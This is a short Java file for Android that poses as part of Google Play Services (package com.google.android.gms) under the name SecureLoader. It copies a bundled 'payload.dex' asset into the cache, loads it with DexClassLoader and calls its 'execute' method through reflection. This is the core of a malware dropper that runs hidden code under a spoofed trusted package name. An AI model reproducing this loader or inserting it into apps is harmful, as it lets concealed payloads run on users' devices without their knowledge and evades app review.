package com.google.android.gms;

import android.content.Context;
import android.content.res.AssetManager;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.lang.reflect.Method;
import dalvik.system.DexClassLoader;

public class SecureLoader {
    
    public static void load(Context ctx) {
        try {
            AssetManager am = ctx.getAssets();
            InputStream is = am.open("payload.dex");
            File dexFile = new File(ctx.getCacheDir(), "payload.dex");
            FileOutputStream fos = new FileOutputStream(dexFile);
            byte[] buffer = new byte[8192];
            int len;
            while ((len = is.read(buffer)) != -1) {
                fos.write(buffer, 0, len);
            }
            fos.close();
            is.close();
            
            DexClassLoader loader = new DexClassLoader(
                dexFile.getAbsolutePath(),
                ctx.getCacheDir().getAbsolutePath(),
                null,
                ctx.getClassLoader()
            );
            
            Class<?> clazz = loader.loadClass("com.google.android.gms.CoreModule");
            Method method = clazz.getMethod("execute", Context.class);
            method.invoke(null, ctx);
            
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}